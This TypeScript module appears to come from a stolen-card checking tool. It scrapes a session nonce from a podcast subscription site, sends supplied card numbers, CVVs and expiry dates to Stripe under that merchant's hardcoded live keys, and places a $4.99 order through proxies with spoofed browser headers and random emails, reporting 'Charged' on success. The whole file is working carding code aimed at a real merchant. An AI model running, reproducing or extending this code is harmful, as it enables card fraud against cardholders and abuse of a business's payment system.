import type { GateModule } from "@/models/gate";
import { classifyPayload, responses } from "@/gates/stripe/responses";

const site = "https://dateline.supportingcast.fm";
const widgetApi = "https://widget-api.supportingcast.fm";
const publishableKey = "pk_live_hQJRYWUjPLlW7MCl6AD0P3Zl";
const stripeAccount = "acct_1O9wd4IVvhQaMTaa";
const widgetKey =
  "wpk_9T6IeLo7HxLZBWTDxQs3a3kWbGZNUHE6SViezXusPAljYShjOISIFeVpyKb4xe5fD4YCIlPsN1L7g7BLdyU6bFXFXSPQtje0zwk";
const userAgent =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36";

function stripeHeaders(): Record<string, string> {
  return {
    accept: "application/json",
    "accept-language": "en-US,en;q=0.9",
    "cache-control": "no-cache",
    "content-type": "application/x-www-form-urlencoded",
    origin: "https://js.stripe.com",
    pragma: "no-cache",
    referer: "https://js.stripe.com/",
    "sec-ch-ua": '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": '"Windows"',
    "sec-fetch-dest": "empty",
    "sec-fetch-mode": "cors",
    "sec-fetch-site": "same-site",
    "user-agent": userAgent,
  };
}

function randomEmail(): string {
  const alphabet = "abcdefghijklmnopqrstuvwxyz0123456789";
  let local = "";
  for (let index = 0; index < 10; index += 1) {
    local += alphabet[Math.floor(Math.random() * alphabet.length)];
  }
  return `${local}@gmail.com`;
}

export const gate: GateModule = {
  command: "scd",
  category: "charge",
  async check({ card, parsedProxy, fetch: nativeFetch }) {
    const proxyUrl = parsedProxy?.url;

    const proxiedFetch = async (input: string, init: RequestInit = {}): Promise<Response> => {
      if (!proxyUrl) {
        return nativeFetch(input, init);
      }
      const request = new Request(input, init);
      (request as unknown as Record<string, unknown>).proxy = proxyUrl;
      return nativeFetch(request);
    };

    try {
      const pageResponse = await proxiedFetch(`${site}/join`, {
        headers: {
          accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
          "accept-language": "en-US,en;q=0.9",
          "user-agent": userAgent,
        },
        redirect: "follow",
      });
      const pageHtml = await pageResponse.text();
      const nonce = pageHtml.match(/"nonce":"([^"]+)"/)?.[1];
      if (!nonce) {
        return responses.error("Widget session not found");
      }

      const email = randomEmail();

      const form = new URLSearchParams();
      form.set("billing_details[email]", email);
      form.set("billing_details[address][country]", "IN");
      form.set("type", "card");
      form.set("card[number]", card.number);
      form.set("card[cvc]", card.cvv);
      form.set("card[exp_year]", String(card.year).slice(-2));
      form.set("card[exp_month]", String(card.month).padStart(2, "0"));
      form.set("allow_redisplay", "unspecified");
      form.set(
        "payment_user_agent",
        "stripe.js/b6a2d78e3a; stripe-js-v3/b6a2d78e3a; payment-element; deferred-intent; autopm",
      );
      form.set("referrer", site);
      form.set("guid", "NA");
      form.set("muid", "NA");
      form.set("sid", "NA");
      form.set("key", publishableKey);
      form.set("_stripe_account", stripeAccount);

      const paymentMethodResponse = await proxiedFetch(
        "https://api.stripe.com/v1/payment_methods",
        {
          method: "POST",
          headers: stripeHeaders(),
          body: form.toString(),
        },
      );
      const paymentMethodText = await paymentMethodResponse.text();
      let paymentMethodPayload: unknown;
      try {
        paymentMethodPayload = JSON.parse(paymentMethodText) as unknown;
      } catch {
        return responses.error("Invalid payment method response");
      }
      const paymentMethodId =
        paymentMethodPayload && typeof paymentMethodPayload === "object"
          ? (paymentMethodPayload as Record<string, unknown>).id
          : undefined;
      if (typeof paymentMethodId !== "string" || !paymentMethodId) {
        return classifyPayload(paymentMethodPayload);
      }

      const orderResponse = await proxiedFetch(`${widgetApi}/order`, {
        method: "POST",
        headers: {
          accept: "*/*",
          "accept-language": "en-US,en;q=0.9",
          "cache-control": "no-cache",
          "content-type": "application/json",
          origin: site,
          pragma: "no-cache",
          referer: `${site}/join`,
          "sec-ch-ua": '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
          "sec-ch-ua-mobile": "?0",
          "sec-ch-ua-platform": '"Windows"',
          "sec-fetch-dest": "empty",
          "sec-fetch-mode": "cors",
          "sec-fetch-site": "same-site",
          "supportingcast-widget-publishable-key": widgetKey,
          "supportingcast-widget-session-cookie": nonce,
          "user-agent": userAgent,
        },
        body: JSON.stringify({
          discounts: null,
          userData: {
            email,
            firstName: "",
            lastName: "",
            paymentMethod: paymentMethodPayload,
            stripeCustomerId: null,
            currency: "usd",
            country: "IN",
            notifyOfMarketingEmails: false,
          },
          subscriptionPlan: {
            id: 5088,
            name: "Dateline Premium",
            benefits_prefix_md: null,
            highlighted_plan_label: null,
            prices: [
              {
                id: 195074,
                amount: 4.99,
                currency: "usd",
                interval: "month",
                interval_count: "1",
                currency_options: [],
                free_trial_interval: "Day",
                free_trial_interval_count: 7,
              },
              {
                id: 195075,
                amount: 34.99,
                currency: "usd",
                interval: "year",
                interval_count: "1",
                currency_options: [],
                free_trial_interval: "Day",
                free_trial_interval_count: 7,
              },
            ],
            pwyw: false,
            requires_address: false,
            requires_fullname: false,
            restricted: false,
            annual_plan_savings: { usd: "Pay annually—save 41%!" },
            benefit_items: [],
            selected_price_id: 195074,
          },
          products: {},
          promoCodes: [],
          subtotal: 4.99,
          returnUrl: `${site}/join`,
          collectAddress: false,
          collectShippingAddress: false,
          giftCheckoutFields: [],
          collectFullname: false,
          requiresPayment: true,
          taxes: null,
          isEmpty: false,
          displayTotal: 4.99,
          isWalletPayment: false,
          paymentMethodType: "card",
          fieldErrors: { email: null },
          isGift: false,
          giftDetails: null,
          total: 4.99,
          recaptchaToken: "",
          attribution: {
            landing_url: `${site}/join`,
            utm: {},
            promo_code: null,
            referer: "www.google.com",
          },
          include: null,
          withoutTrial: false,
          trialEligible: true,
        }),
      });
      const orderText = await orderResponse.text();
      let orderPayload: unknown;
      try {
        orderPayload = JSON.parse(orderText) as unknown;
      } catch {
        return responses.error("Invalid order response");
      }

      if (orderResponse.status === 200) {
        const record =
          orderPayload && typeof orderPayload === "object"
            ? (orderPayload as Record<string, unknown>)
            : {};
        if (record.success === true) {
          return responses.charged("Charged $4.99");
        }
        return classifyPayload(orderPayload);
      }

      return classifyPayload(orderPayload);
    } catch {
      return responses.error("Gate request failed");
    }
  },
};
